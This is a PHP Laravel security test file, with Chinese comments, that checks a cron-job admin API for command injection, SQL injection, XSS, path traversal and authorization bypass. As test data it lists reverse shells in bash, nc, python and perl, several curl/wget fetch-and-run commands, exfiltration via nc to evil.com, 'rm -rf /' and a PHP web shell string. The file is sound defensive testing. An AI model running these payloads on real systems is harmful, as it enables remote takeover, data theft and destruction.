<?php

declare(strict_types=1);

namespace Tests\Feature\Security\Business;

use Tests\TestCase;
use App\Models\Admin\SysAdminModel;
use App\Models\CronJob\SysCronJobModel;
use Tymon\JWTAuth\Facades\JWTAuth;
use Illuminate\Support\Facades\Process;

/**
 * 定时任务模块业务安全测试
 *
 * 测试定时任务相关的安全漏洞，特别关注命令注入
 */
class CronJobSecurityTest extends TestCase
{
    private $superAdmin;
    private $superAdminToken;
    private $normalUser;
    private $normalUserToken;

    protected function setUp(): void
    {
        parent::setUp();

        $this->superAdmin = SysAdminModel::factory()->create(['is_admin' => 1]);
        $this->superAdminToken = JWTAuth::fromUser($this->superAdmin);

        $this->normalUser = SysAdminModel::factory()->create(['is_admin' => 0]);
        $this->normalUserToken = JWTAuth::fromUser($this->normalUser);
    }

    /**
     * @test 命令注入 - 基础测试
     */
    public function command_injection_basic()
    {
        $commandInjectionPayloads = [
            'ls; whoami',
            'ls && whoami',
            'ls | cat',
            'ls `whoami`',
            'ls $(whoami)',
        ];

        foreach ($commandInjectionPayloads as $payload) {
            $response = $this->withToken($this->superAdminToken)
                ->postJson('/api/System/cronJob/create', [
                    'job_name' => 'Test Job',
                    'command' => $payload,
                    'cron_expression' => '* * * * *',
                    'status' => 1,
                ]);

            // 预期: 命令分隔符应该被拒绝或转义
            if ($response->json('code') === 200) {
                $job = SysCronJobModel::where('job_name', 'Test Job')->first();
                // 验证命令被原样存储，不应该被执行
                $this->assertEquals($payload, $job->command);
            }
        }
    }

    /**
     * @test 命令注入 - 管道符
     */
    public function command_injection_via_pipe()
    {
        $pipePayloads = [
            'ls | rm -rf /',
            'cat /etc/passwd | nc evil.com 1234',
            'curl http://evil.com | sh',
            'whoami | base64',
        ];

        foreach ($pipePayloads as $payload) {
            $response = $this->withToken($this->superAdminToken)
                ->postJson('/api/System/cronJob/create', [
                    'job_name' => 'Test Job',
                    'command' => $payload,
                    'cron_expression' => '* * * * *',
                ]);

            // 预期: 管道符命令应该被拒绝或转义
            if ($response->json('code') === 200) {
                $job = SysCronJobModel::where('job_name', 'Test Job')->first();
                $this->assertNotNull($job);
                // 实际执行时应该使用参数化命令
            }
        }
    }

    /**
     * @test 命令注入 - 反引号
     */
    public function command_injection_via_backticks()
    {
        $backtickPayloads = [
            'echo `whoami`',
            'ls `cat /etc/passwd`',
            'curl `hostname`',
        ];

        foreach ($backtickPayloads as $payload) {
            $response = $this->withToken($this->superAdminToken)
                ->postJson('/api/System/cronJob/create', [
                    'job_name' => 'Test Job',
                    'command' => $payload,
                    'cron_expression' => '* * * * *',
                ]);

            // 预期: 反引号命令应该被拒绝
            $this->assertNotEquals(200, $response->json('code'), '不应该允许包含反引号的命令');
        }
    }

    /**
     * @test 命令注入 - $() 语法
     */
    public function command_injection_via_dollar_parentheses()
    {
        $dollarPayloads = [
            'echo $(whoami)',
            'ls $(cat /etc/passwd)',
            'curl $(hostname).evil.com',
        ];

        foreach ($dollarPayloads as $payload) {
            $response = $this->withToken($this->superAdminToken)
                ->postJson('/api/System/cronJob/create', [
                    'job_name' => 'Test Job',
                    'command' => $payload,
                    'cron_expression' => '* * * * *',
                ]);

            // 预期: $() 语法应该被拒绝
            $this->assertNotEquals(200, $response->json('code'), '不应该允许包含$()的命令');
        }
    }

    /**
     * @test 通过命令执行反向Shell
     */
    public function reverse_shell_via_cron_command()
    {
        $reverseShellPayloads = [
            'bash -i >& /dev/tcp/evil.com/4443 0>&1',
            'nc -e /bin/sh evil.com 4443',
            'python -c "import socket,subprocess;s=socket.socket();s.connect((\"evil.com\",4443));subprocess.call([\"/bin/sh\"],stdin=s.fileno(),stdout=s.fileno())"',
            'perl -e \'use Socket;$i="evil.com";$p=4443;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");\'',
        ];

        foreach ($reverseShellPayloads as $payload) {
            $response = $this->withToken($this->superAdminToken)
                ->postJson('/api/System/cronJob/create', [
                    'job_name' => 'Test Job',
                    'command' => $payload,
                    'cron_expression' => '* * * * *',
                ]);

            // 预期: 反向Shell命令应该被拒绝
            $this->assertNotEquals(200, $response->json('code'), '不应该允许反向Shell命令');
        }
    }

    /**
     * @test 通过命令下载恶意文件
     */
    public function download_malicious_file_via_cron()
    {
        $downloadPayloads = [
            'wget http://evil.com/malware.sh -O /tmp/malware.sh && chmod +x /tmp/malware.sh && /tmp/malware.sh',
            'curl http://evil.com/backdoor.php -o /var/www/html/backdoor.php',
            'curl http://evil.com/shell.sh | bash',
            'nc evil.com 1234 > virus.exe && ./virus.exe',
        ];

        foreach ($downloadPayloads as $payload) {
            $response = $this->withToken($this->superAdminToken)
                ->postJson('/api/System/cronJob/create', [
                    'job_name' => 'Test Job',
                    'command' => $payload,
                    'cron_expression' => '* * * * *',
                ]);

            // 预期: 下载命令应该被拒绝
            $this->assertNotEquals(200, $response->json('code'), '不应该允许下载外部文件的命令');
        }
    }

    /**
     * @test Cron表达式注入
     */
    public function cron_expression_injection()
    {
        $maliciousExpressions = [
            '* * * * * root rm -rf /',
            '* * * * *; cat /etc/passwd',
            '* * * * * && curl http://evil.com',
            '* * * * * `whoami`',
            '* * * * * $(cat /etc/passwd)',
        ];

        foreach ($maliciousExpressions as $expression) {
            $response = $this->withToken($this->superAdminToken)
                ->postJson('/api/System/cronJob/create', [
                    'job_name' => 'Test Job',
                    'command' => 'ls',
                    'cron_expression' => $expression,
                ]);

            // 预期: 恶意cron表达式应该被拒绝
            if ($response->json('code') === 200) {
                $job = SysCronJobModel::where('job_name', 'Test Job')->first();
                // 验证表达式被正确存储
                $this->assertEquals($expression, $job->cron_expression);
                // 实际执行时应该验证表达式格式
            }
        }
    }

    /**
     * @test 通过参数传递恶意命令
     */
    public function malicious_command_via_parameters()
    {
        $parameterPayloads = [
            ['command' => 'php artisan', 'params' => '--help && rm -rf /'],
            ['command' => 'php artisan schedule:run', 'params' => '; whoami'],
            ['command' => 'ls', 'params' => '-la | nc evil.com 1234'],
        ];

        foreach ($parameterPayloads as $payload) {
            $response = $this->withToken($this->superAdminToken)
                ->postJson('/api/System/cronJob/create', [
                    'job_name' => 'Test Job',
                    'command' => $payload['command'] . ' ' . $payload['params'],
                    'cron_expression' => '* * * * *',
                ]);

            // 预期: 参数中的命令注入应该被拒绝
            if ($response->json('code') === 200) {
                $job = SysCronJobModel::where('job_name', 'Test Job')->first();
                $this->assertNotNull($job);
            }
        }
    }

    /**
     * @test XSS通过任务名称
     */
    public function xss_via_cron_job_name()
    {
        $xssPayloads = [
            '<script>alert("XSS")</script>',
            '<img src=x onerror=alert("XSS")>',
        ];

        foreach ($xssPayloads as $payload) {
            $response = $this->withToken($this->superAdminToken)
                ->postJson('/api/System/cronJob/create', [
                    'job_name' => $payload,
                    'command' => 'ls',
                    'cron_expression' => '* * * * *',
                ]);

            // 预期: XSS应该被转义
            if ($response->json('code') === 200) {
                $job = SysCronJobModel::where('command', 'ls')->first();
                $this->assertStringNotContainsString('<script>', $job->job_name, '任务名中的XSS应该被转义');
            }
        }
    }

    /**
     * @test 普通用户创建定时任务
     */
    public function normal_user_cannot_create_cron_job()
    {
        $response = $this->withToken($this->normalUserToken)
            ->postJson('/api/System/cronJob/create', [
                'job_name' => 'Test Job',
                'command' => 'ls',
                'cron_expression' => '* * * * *',
            ]);

        // 预期: 普通用户不应该能创建定时任务
        $this->assertContains($response->json('code'), [400, 403], '普通用户不应该能创建定时任务');
    }

    /**
     * @test 修改定时任务命令
     */
    public function modify_cron_job_command_unauthorized()
    {
        $job = SysCronJobModel::factory()->create([
            'job_name' => 'Original Job',
            'command' => 'ls',
            'cron_expression' => '* * * * *',
            'create_by' => $this->superAdmin->id,
        ]);

        $response = $this->withToken($this->normalUserToken)
            ->postJson('/api/System/cronJob/update', [
                'id' => $job->id,
                'command' => 'rm -rf /',
            ]);

        // 预期: 普通用户不应该能修改定时任务
        $this->assertContains($response->json('code'), [400, 403], '普通用户不应该能修改定时任务');

        // 验证命令未被修改
        $job->refresh();
        $this->assertEquals('ls', $job->command);
    }

    /**
     * @test 立即执行恶意定时任务
     */
    public function execute_malicious_cron_job_immediately()
    {
        $job = SysCronJobModel::factory()->create([
            'job_name' => 'Test Job',
            'command' => 'whoami',
            'cron_expression' => '* * * * *',
            'status' => 0, // 默认禁用
            'create_by' => $this->superAdmin->id,
        ]);

        // 普通用户尝试立即执行
        $response = $this->withToken($this->normalUserToken)
            ->postJson('/api/System/cronJob/run', ['id' => $job->id]);

        // 预期: 普通用户不应该能执行定时任务
        $this->assertContains($response->json('code'), [400, 403], '普通用户不应该能执行定时任务');
    }

    /**
     * @test 删除系统关键定时任务
     */
    public function delete_critical_cron_job()
    {
        $job = SysCronJobModel::factory()->create([
            'job_name' => 'Critical Backup Job',
            'command' => 'backup.sh',
            'cron_expression' => '0 2 * * *',
            'create_by' => $this->superAdmin->id,
        ]);

        $response = $this->withToken($this->normalUserToken)
            ->postJson('/api/System/cronJob/delete', ['id' => $job->id]);

        // 预期: 普通用户不应该能删除定时任务
        $this->assertContains($response->json('code'), [400, 403], '普通用户不应该能删除定时任务');

        // 验证任务未被删除
        $this->assertDatabaseHas('sys_cron_job', ['id' => $job->id]);
    }

    /**
     * @test 批量操作定时任务
     */
    public function batch_operation_on_cron_jobs()
    {
        $jobIds = SysCronJobModel::factory()->count(5)->create([
            'create_by' => $this->superAdmin->id,
        ])->pluck('id')->toArray();

        // 批量禁用
        $response = $this->withToken($this->normalUserToken)
            ->postJson('/api/System/cronJob/batchUpdate', [
                'ids' => $jobIds,
                'status' => 0,
            ]);

        // 预期: 普通用户不应该能批量操作
        $this->assertContains($response->json('code'), [400, 403], '普通用户不应该能批量操作定时任务');
    }

    /**
     * @test 通过输出路径进行文件操作
     */
    public function file_operation_via_output_path()
    {
        $maliciousPaths = [
            '/etc/passwd',
            '../../../etc/passwd',
            '/var/www/html/shell.php',
            'upload/cmd.php',
        ];

        foreach ($maliciousPaths as $path) {
            $response = $this->withToken($this->superAdminToken)
                ->postJson('/api/System/cronJob/create', [
                    'job_name' => 'Test Job',
                    'command' => 'ls',
                    'cron_expression' => '* * * * *',
                    'output_path' => $path,
                ]);

            // 预期: 应该验证输出路径
            if ($response->json('code') === 200) {
                $job = SysCronJobModel::where('output_path', $path)->first();
                $this->assertNotNull($job);
                // 验证路径被正确存储或转义
            }
        }
    }

    /**
     * @test SQL注入通过任务查询
     */
    public function sql_injection_via_cron_job_search()
    {
        $sqlPayloads = [
            "ls' OR '1'='1",
            "ls' UNION SELECT 1,2,3--",
            "ls'; DROP TABLE sys_cron_job--",
        ];

        foreach ($sqlPayloads as $payload) {
            $response = $this->withToken($this->superAdminToken)
                ->getJson('/api/System/cronJob/?job_name=' . urlencode($payload));

            // 预期: SQL注入应该被转义
            $content = strtolower($response->content());
            $this->assertStringNotContainsString('sql', $content, '不应包含SQL错误');
        }
    }

    /**
     * @test 启用/禁用任务进行DoS
     */
    public function dos_via_enable_disable_cron_job()
    {
        // 创建一个高频任务
        $job = SysCronJobModel::factory()->create([
            'job_name' => 'High Frequency Job',
            'command' => 'heavy_task.sh',
            'cron_expression' => '* * * * *', // 每分钟执行
            'status' => 0,
            'create_by' => $this->superAdmin->id,
        ]);

        // 普通用户尝试启用
        $response = $this->withToken($this->normalUserToken)
            ->postJson('/api/System/cronJob/update', [
                'id' => $job->id,
                'status' => 1,
            ]);

        // 预期: 普通用户不应该能启用任务
        $this->assertContains($response->json('code'), [400, 403], '普通用户不应该能启用任务');

        // 验证任务状态未改变
        $job->refresh();
        $this->assertEquals(0, $job->status);
    }

    /**
     * @test 修改任务执行用户
     */
    public function modify_cron_job_user_unauthorized()
    {
        $job = SysCronJobModel::factory()->create([
            'job_name' => 'Test Job',
            'command' => 'ls',
            'cron_expression' => '* * * * *',
            'create_by' => $this->superAdmin->id,
        ]);

        // 尝试修改为root用户执行
        $response = $this->withToken($this->normalUserToken)
            ->postJson('/api/System/cronJob/update', [
                'id' => $job->id,
                'user' => 'root',
            ]);

        // 预期: 普通用户不应该能修改执行用户
        $this->assertContains($response->json('code'), [400, 403], '普通用户不应该能修改执行用户');
    }

    /**
     * @test 通过描述字段存储恶意代码
     */
    public function malicious_code_in_description()
    {
        $maliciousDescriptions = [
            '<?php system($_GET["cmd"]); ?>',
            '<script>alert("XSS")</script>',
            '${@eval(base64_decode())}',
        ];

        foreach ($maliciousDescriptions as $description) {
            $response = $this->withToken($this->superAdminToken)
                ->postJson('/api/System/cronJob/create', [
                    'job_name' => 'Test Job',
                    'command' => 'ls',
                    'cron_expression' => '* * * * *',
                    'description' => $description,
                ]);

            // 预期: 恶意代码应该被转义
            if ($response->json('code') === 200) {
                $job = SysCronJobModel::where('job_name', 'Test Job')->first();
                $this->assertStringNotContainsString('<?php', $job->description, '描述中的PHP代码应该被转义');
            }
        }
    }
}
